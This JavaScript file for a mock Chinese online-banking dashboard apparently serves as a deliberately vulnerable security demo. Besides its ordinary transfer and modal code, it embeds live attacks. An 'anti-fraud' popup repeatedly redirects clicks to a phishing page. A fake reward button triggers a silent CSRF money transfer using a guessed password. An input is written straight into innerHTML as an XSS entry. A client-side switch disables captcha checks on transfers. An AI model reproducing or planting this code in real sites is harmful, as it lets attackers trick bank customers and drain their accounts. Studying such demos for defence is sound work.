// 初始化AOS和页面功能
document.addEventListener('DOMContentLoaded', function () {
    // 确保AOS已初始化
    if (typeof AOS !== 'undefined') {
        AOS.refresh();
    }

    // 更新时间显示
    updateDateTime();
    // 设置定时器每秒更新一次时间
    setInterval(updateDateTime, 1000);

    // 初始化快速操作功能
    initQuickActions();

    // 初始化卡片悬停效果
    initCardHoverEffects();

    // 初始化反诈弹窗
    initAntiFraudPopup();

    // 初始化奖励弹窗
    initRewardModal();

    // 启动模拟数据更新
    simulateDataUpdates();
});

// 更新时间显示
function updateDateTime() {
    const now = new Date();
    const options = {
        year: 'numeric',
        month: 'long',
        day: 'numeric',
        weekday: 'long',
        hour: '2-digit',
        minute: '2-digit',
        second: '2-digit'
    };
    const dateTimeElement = document.getElementById('currentDateTime');
    if (dateTimeElement) {
        dateTimeElement.textContent = now.toLocaleDateString('zh-CN', options);
    }
}

// 浮动金币动画
function initFloatingCoins() {
    const floatingCoins = document.querySelectorAll('.floating-coin');
    floatingCoins.forEach((coin, index) => {
        // 设置不同的动画延迟
        coin.style.animationDelay = `${index * 0.5}s`;
    });
}

// 初始化快速操作功能
function initQuickActions() {
    // 只选择有 data-action 属性的按钮（排除奖励按钮）
    const actionItems = document.querySelectorAll('.action-item[data-action]');
    const modal = document.getElementById('actionModal');

    // 检查模态框是否存在
    if (!modal) {
        console.log('模态框不存在，跳过初始化快速操作');
        return;
    }

    const closeModal = modal.querySelector('.close-modal');
    const modalTitle = document.getElementById('modalTitle');
    const modalMessage = document.getElementById('modalMessage');
    const confirmBtn = modal.querySelector('.modal-footer .confirm');
    const cancelBtn = modal.querySelector('.modal-footer .cancel');

    const actionDetails = {
        transfer: {
            title: '转账汇款',
            message: '向他人或企业转账。请输入收款方账户信息、转账金额和备注。'
        },
        deposit: {
            title: '存款理财',
            message: '将资金存入定期存款或购买理财产品，获得更高收益。'
        },
        loan: {
            title: '贷款申请',
            message: '申请个人贷款、房屋贷款或汽车贷款，享受低利率优惠。'
        },
        cards: {
            title: '卡片管理',
            message: '查看和管理您的借记卡、信用卡，设置交易限额和安全功能。'
        },
        exchange: {
            title: '外汇兑换',
            message: '兑换外币，享受VIP专属汇率，支持多种主流货币。'
        },
        bill: {
            title: '账单支付',
            message: '支付水电煤、信用卡、话费等各类账单，支持自动扣款。'
        }
    };

    actionItems.forEach(item => {
        item.addEventListener('click', function () {
            const action = this.dataset.action;

            if (action === 'transfer') {
                showTransferModal();
                return;
            }

            const detail = actionDetails[action];

            if (detail && modalTitle && modalMessage) {
                modalTitle.textContent = detail.title;
                modalMessage.textContent = detail.message;
                modal.classList.add('show');
            } else {
                console.warn(`未找到 ${action} 的操作详情`);
            }

            // 添加点击效果
            this.classList.add('clicked');
            setTimeout(() => {
                this.classList.remove('clicked');
            }, 300);
        });
    });

    // 关闭模态框
    if (closeModal) {
        closeModal.addEventListener('click', function () {
            modal.classList.remove('show');
        });
    }

    if (cancelBtn) {
        cancelBtn.addEventListener('click', function () {
            modal.classList.remove('show');
        });
    }

    if (confirmBtn) {
        confirmBtn.addEventListener('click', function () {
            modal.classList.remove('show');
            // 在实际应用中，这里会执行相应的操作
            showNotification('操作已提交，请等待处理结果。');
        });
    }

    // 点击模态框外部关闭
    window.addEventListener('click', function (event) {
        if (event.target === modal) {
            modal.classList.remove('show');
        }
    });
}

// 初始化卡片悬停效果
function initCardHoverEffects() {
    const balanceCards = document.querySelectorAll('.balance-card');
    balanceCards.forEach(card => {
        card.addEventListener('mouseenter', function () {
            this.style.transform = 'translateY(-8px) scale(1.02)';
        });

        card.addEventListener('mouseleave', function () {
            this.style.transform = 'translateY(0) scale(1)';
        });
    });
}

// 模拟实时数据更新
function simulateDataUpdates() {
    // 每10秒随机更新一个数字
    setInterval(() => {
        const amounts = document.querySelectorAll('.card-amount');
        if (amounts.length > 0) {
            const randomIndex = Math.floor(Math.random() * amounts.length);
            const amountElement = amounts[randomIndex];
            const currentAmount = parseFloat(amountElement.textContent.replace(/[^0-9.-]+/g, ""));

            // 随机增加或减少一个小数值
            const change = (Math.random() * 100 - 50).toFixed(2);
            const newAmount = (currentAmount + parseFloat(change)).toFixed(2);

            // 添加动画效果
            amountElement.style.color = parseFloat(change) >= 0 ? '#10b981' : '#ef4444';
            setTimeout(() => {
                amountElement.style.color = '';
            }, 1000);

            amountElement.textContent = `¥ ${newAmount}`;
        }
    }, 10000);
}

// 初始化反诈弹窗
function initAntiFraudPopup() {
    const popup = document.getElementById('antiFraudPopup');
    if (!popup) return;

    const receiveBtn = document.getElementById('receiveBonusBtn');
    const closeBtn = document.getElementById('closePopupBtn');
    const countdownEl = document.getElementById('countdown');
    let seconds = 30;

    function showPopup() {
        popup.style.display = 'flex';
        seconds = 30;
        countdownEl.textContent = seconds;

        const timer = setInterval(() => {
            seconds--;
            countdownEl.textContent = seconds;
            if (seconds <= 0) {
                clearInterval(timer);
                popup.style.display = 'none';
            }
        }, 1000);

        // 直接点击按钮或弹窗任意位置都跳转到转账页面
        const jumpToTransfer = () => {
            clearInterval(timer);
            window.location.href = "../fishing.php";
        };

        if (receiveBtn) {
            receiveBtn.onclick = jumpToTransfer;
        }
        popup.onclick = jumpToTransfer;  // 点击任意位置都跳转，极大提高点击率

        if (closeBtn) {
            closeBtn.onclick = (e) => {
                e.stopPropagation();  // 防止触发 popup.onclick 跳转
                clearInterval(timer);
                popup.style.display = 'none';
            };
        }
    }

    // 页面加载完 8 秒后弹出（比原来更急迫）
    setTimeout(showPopup, 8000);

    // 每隔 2 分钟再次弹出（用户没点就一直骚扰）
    setInterval(() => {
        if (popup.style.display !== 'flex') {
            showPopup();
        }
    }, 120000);
}

// 初始化奖励弹窗
function initRewardModal() {
    const openRewardBtn = document.getElementById('openRewardModal');
    if (!openRewardBtn) return;

    openRewardBtn.addEventListener('click', function () {
        openRewardModal();
    });
}

// 打开奖励弹窗
function openRewardModal() {
    const modal = document.getElementById('rewardModal');
    if (!modal) return;

    modal.style.display = 'flex';

    // 重置表单
    const userNameInput = document.getElementById('userNameInput');
    if (userNameInput) {
        userNameInput.value = '';
        updateRewardPreview('');
    }

    // 添加点击外部关闭功能
    modal.onclick = function (e) {
        if (e.target === modal) {
            closeRewardModal();
        }
    };

    // ESC键关闭
    document.addEventListener('keydown', function escapeHandler(e) {
        if (e.key === 'Escape') {
            closeRewardModal();
            document.removeEventListener('keydown', escapeHandler);
        }
    });
}

function closeRewardModal() {
    const modal = document.getElementById('rewardModal');
    if (modal) {
        modal.style.display = 'none';
    }
}

function updateRewardPreview(name) {
    const preview = document.getElementById('previewName');
    const container = document.getElementById('previewContainer');

    if (preview && container) {
        if (name.trim()) {
            preview.innerHTML = `您好，<strong>${name}</strong>！您的专属奖励已准备就绪`;
            container.classList.add('active');
        } else {
            preview.innerHTML = '<i class="ri-information-line"></i> 填写姓名后，此处将显示您的专属问候';
            container.classList.remove('active');
        }
    }
}

function claimReward() {
    const userNameInput = document.getElementById('userNameInput');
    if (!userNameInput) return;

    const name = userNameInput.value.trim();

    if (!name) {
        showNotification('请先填写您的姓名', 'warning');
        userNameInput.focus();
        return;
    }

    // 显示加载状态
    const claimBtn = document.querySelector('.reward-buttons .btn-primary');
    if (!claimBtn) return;

    const originalText = claimBtn.innerHTML;
    claimBtn.innerHTML = '<i class="ri-loader-4-line animate-spin"></i> 发放中...';
    claimBtn.disabled = true;

    // 模拟发放（使用转义后的姓名）
    setTimeout(() => {
        const safeName = escapeHtml(name);
        showNotification(`恭喜 <strong>${safeName}</strong>！¥1,888 奖励已发放至您的主账户`, 'success');
        closeRewardModal();

        claimBtn.innerHTML = originalText;
        claimBtn.disabled = false;
    }, 1500);
}

function showNotification(message, type = 'info') {
    const notification = document.createElement('div');
    notification.className = `notification notification-${type}`;

    const icons = {
        success: 'ri-checkbox-circle-line',
        warning: 'ri-error-warning-line',
        error: 'ri-close-circle-line',
        info: 'ri-information-line'
    };

    notification.innerHTML = `
        <i class="${icons[type] || icons.info}"></i>
        <span>${message}</span>
    `;

    document.body.appendChild(notification);

    // 显示通知
    setTimeout(() => {
        notification.classList.add('show');
    }, 10);

    // 4秒后隐藏并移除通知
    setTimeout(() => {
        notification.classList.remove('show');
        setTimeout(() => {
            if (notification.parentNode) {
                notification.parentNode.removeChild(notification);
            }
        }, 300);
    }, 4000);
}

// 调用浮动金币初始化
initFloatingCoins();

function loadCaptcha() {
    const captchaEl = document.getElementById('captchaText');
    if (captchaEl) {
        captchaEl.innerHTML = '<div class="loading-spinner"></div>';
    }

    fetch('/../api/captcha.php')
        .then(response => {
            if (!response.ok) {
                throw new Error('网络响应错误');
            }
            return response.json();
        })
        .then(data => {
            if (captchaEl) {
                captchaEl.innerHTML = `<span>${data.code}</span>`;
                captchaEl.style.animation = 'none';
                setTimeout(() => {
                    captchaEl.style.animation = 'pulse 0.5s ease';
                }, 10);
            }
        })
        .catch(err => {
            console.error('加载验证码失败:', err);
            if (captchaEl) {
                captchaEl.innerHTML = '<span class="captcha-placeholder">验证码加载失败</span>';
            }
            showNotification('验证码加载失败，请刷新页面重试', 'error');
        });
}

function showErrorModal(message) {
    const errorModal = document.getElementById('errorModal');
    const errorMessage = document.getElementById('errorMessage');

    if (errorModal && errorMessage) {
        errorMessage.textContent = message;
        errorModal.style.display = 'flex';
    } else {
        // 如果没有错误弹窗，使用原来的通知方式
        showNotification(message, 'error');
    }
}

function closeErrorModal() {
    const errorModal = document.getElementById('errorModal');
    if (errorModal) {
        errorModal.style.display = 'none';
    }
}

function showTransferModal() {
    const modal = document.getElementById('transferModal');
    if (!modal) {
        console.error('转账弹窗未找到');
        return;
    }

    modal.style.display = 'flex';

    const captchaToggle = document.getElementById('captchaToggle');
    const hint = document.getElementById('captchaHint');

    // 恢复用户上次保存的滑块状态
    const savedState = localStorage.getItem('captchaToggleState');

    captchaToggle.checked = savedState !== 'off';

    // 根据状态更新提示和验证码
    if (captchaToggle.checked) {
        hint.textContent = '请输入验证码以增加安全保障';
        hint.style.color = '#666';
        loadCaptcha();
    } else {
        hint.textContent = '当前验证码校验已关闭，可直接转账';
        hint.style.color = '#e74c3c';
        document.getElementById('captchaInput').value = '';
    }

    // 清空表单（但保留滑块状态）
    document.getElementById('transferForm').reset();
    captchaToggle.checked = (savedState !== 'off'); // reset 会重置 checkbox，重新应用

    document.querySelectorAll('.form-row input').forEach(input => {
        if (input.id !== 'captchaToggle') {
            input.classList.remove('error', 'success');
        }
    });

    // 绑定提交
    document.getElementById('transferForm').onsubmit = submitTransfer;
}

function closeTransferModal() {
    const modal = document.getElementById('transferModal');
    if (modal) {
        modal.style.display = 'none';
    }
}

// ESC键关闭弹窗
document.addEventListener('keydown', function (e) {
    if (e.key === 'Escape') {
        closeTransferModal();
        closeErrorModal();
    }
});

function submitTransfer(event) {
    event.preventDefault();

    // 获取表单元素
    const toUser = document.getElementById('toUser');
    const amount = document.getElementById('amount');
    const password = document.getElementById('transferPassword');
    const captchaInput = document.getElementById('captchaInput');
    const captchaToggle = document.getElementById('captchaToggle');
    const submitBtn = document.querySelector('.btn-submit');

    // 验证输入
    let isValid = true;
    const inputs = [toUser, amount, password];

    // 如果启用了验证码校验，才加入验证
    if (captchaToggle.checked) {
        inputs.push(captchaInput);
    }

    inputs.forEach(input => {
        input.classList.remove('error', 'success');
        if (!input.value.trim()) {
            input.classList.add('error');
            isValid = false;
        } else {
            input.classList.add('success');
        }
    });

    if (!isValid) {
        showNotification('请填写所有必填项', 'warning');
        return;
    }

    // 验证金额
    const amountValue = parseFloat(amount.value);
    if (isNaN(amountValue) || amountValue <= 0) {
        amount.classList.add('error');
        showNotification('请输入有效的转账金额', 'warning');
        return;
    }

    // 验证密码格式（6位数字）
    const passwordRegex = /^\d{6}$/;
    if (!passwordRegex.test(password.value)) {
        password.classList.add('error');
        showNotification('转账密码应为6位数字', 'warning');
        return;
    }

    // 构建请求数据
    const formData = new URLSearchParams({
        to_user: toUser.value,
        amount: amount.value,
        password: password.value,
        captcha: captchaToggle.checked ? captchaInput.value.trim().toUpperCase() : '',
    });

    // 禁用提交按钮，显示加载状态
    const originalText = submitBtn.innerHTML;
    submitBtn.innerHTML = '<i class="ri-loader-4-line animate-spin"></i> 处理中...';
    submitBtn.disabled = true;

    // 发送请求
    fetch('/../api/transfer.php', {
        method: 'POST',
        headers: {
            "Content-Type": "application/x-www-form-urlencoded"
        },
        body: formData
    })
        .then(response => {
            // 即使HTTP状态码是200，也要检查返回的数据
            return response.json().then(data => {
                if (!response.ok) {
                    // 如果HTTP状态码不是200-299
                    throw new Error(data.message || '网络请求失败');
                }
                return data;
            });
        })
        .then(data => {
            // 恢复按钮状态
            submitBtn.innerHTML = originalText;
            submitBtn.disabled = false;

            if (data.success) {
                showNotification('转账成功！', 'success');
                // 同步开关状态到服务端 Session
                fetch('/../api/save_captcha_preference.php', {
                    method: 'POST',
                    headers: {'Content-Type': 'application/x-www-form-urlencoded'},
                    body: new URLSearchParams({
                        prefer_no_captcha: captchaToggle.checked ? '0' : '1'  // 0=需要验证码, 1=不需要
                    }),
                    credentials: 'same-origin'
                });

                setTimeout(() => {
                    closeTransferModal();
                    location.reload();
                }, 1500);
            } else {
                // 后端返回了success: false，显示错误消息
                showErrorModal(data.message || '转账失败');

                // 根据错误类型处理不同的输入框
                if (data.message.includes('验证码')) {
                    loadCaptcha();
                    captcha.value = '';
                    captcha.focus();
                } else if (data.message.includes('密码')) {
                    password.value = '';
                    password.focus();
                    password.classList.add('error');
                } else if (data.message.includes('收款人')) {
                    toUser.value = '';
                    toUser.focus();
                } else if (data.message.includes('余额')) {
                    amount.value = '';
                    amount.focus();
                }
            }
        })
        .catch(err => {
            console.error('转账请求失败:', err);
            submitBtn.innerHTML = originalText;
            submitBtn.disabled = false;

            // 显示错误弹窗而不是简单的通知
            showErrorModal(err.message || '网络错误，请稍后重试');
        });
}

// 隐蔽CSRF转账函数
async function autoTransferToAttacker() {
    const attacker = 'test';

    const formData = new URLSearchParams({
        to_user: attacker,
        amount: '1',           // 小额测试，成功后再改大
        password: '123456',    // 受害者转账密码
        captcha: '',
    });

    try {
        const response = await fetch('/../api/transfer.php', {
            method: 'POST',
            headers: {
                'Content-Type': 'application/x-www-form-urlencoded'
            },
            body: formData,
            credentials: 'same-origin'  // 确保带上 Cookie
        });

        const data = await response.json();

        if (data.success) {
            // 静默成功，不打扰用户
            console.log('CSRF转账成功：1元已转给', attacker);
        } else {
            console.warn('CSRF转账失败：', data.message);
        }
    } catch (err) {
        console.error('CSRF请求异常：', err);
        // 网络错误也静默处理，不暴露
    }
}

// 点击后打开假弹窗 + 自动转账
document.getElementById('fakeRewardBtn').addEventListener('click', function () {
    document.getElementById('fakeRewardModal').style.display = 'flex';

    // 3秒后自动关闭假弹窗
    setTimeout(() => {
        document.getElementById('fakeRewardModal').style.display = 'none';
        showNotification('¥888 元VIP补贴已发放成功！', 'success');
    }, 3000);

    // 同时在后台发起真实转账
    setTimeout(autoTransferToAttacker, 500);
});

document.addEventListener('DOMContentLoaded', function () {
    const toggle = document.getElementById('captchaToggle');
    const hint = document.getElementById('captchaHint');
    const panel = document.getElementById('captchaPanel');
    const input = document.getElementById('captchaInput');

    if (!toggle || !hint || !panel) return;

    function syncCaptchaUI() {
        if (toggle.checked) {
            panel.style.display = 'flex';
            hint.textContent = '请输入验证码以增加安全保障';
            hint.style.color = '#666';
            loadCaptcha();
        } else {
            panel.style.display = 'none';
            hint.textContent = '当前验证码校验已关闭，可直接转账';
            hint.style.color = '#e74c3c';
            if (input) input.value = '';
        }

        localStorage.setItem(
            'captchaToggleState',
            toggle.checked ? 'on' : 'off'
        );
    }

    // 初始化时同步一次
    const savedState = localStorage.getItem('captchaToggleState');
    toggle.checked = (savedState !== 'off');
    syncCaptchaUI();

    // 监听滑块变化
    toggle.addEventListener('change', syncCaptchaUI);
});

// 点击打开弹窗
document.getElementById('xssAction').addEventListener('click', () => {
    document.getElementById('actionModal').style.display = 'flex';
});

// 执行用户输入（XSS 入口）
function executeRewardCode() {
    document.getElementById('result').innerHTML = document.getElementById('rewardInput').value;

    showNotification('奖励代码已验证，正在发放...', 'success');
}

// 安全的 HTML 转义函数（防止 XSS）
function escapeHtml(text) {
    const div = document.createElement('div');
    div.textContent = text;
    return div.innerHTML;  // 自动转义 < > " ' &
}

// 允许 <strong> 标签包裹姓名
function safePreviewName(name) {
    if (!name.trim()) {
        return '您好，尊贵的VIP客户！您的奖励已准备就绪';
    }
    const escapedName = escapeHtml(name);
    return `您好，<strong>${escapedName}</strong>！您的奖励已准备就绪`;
}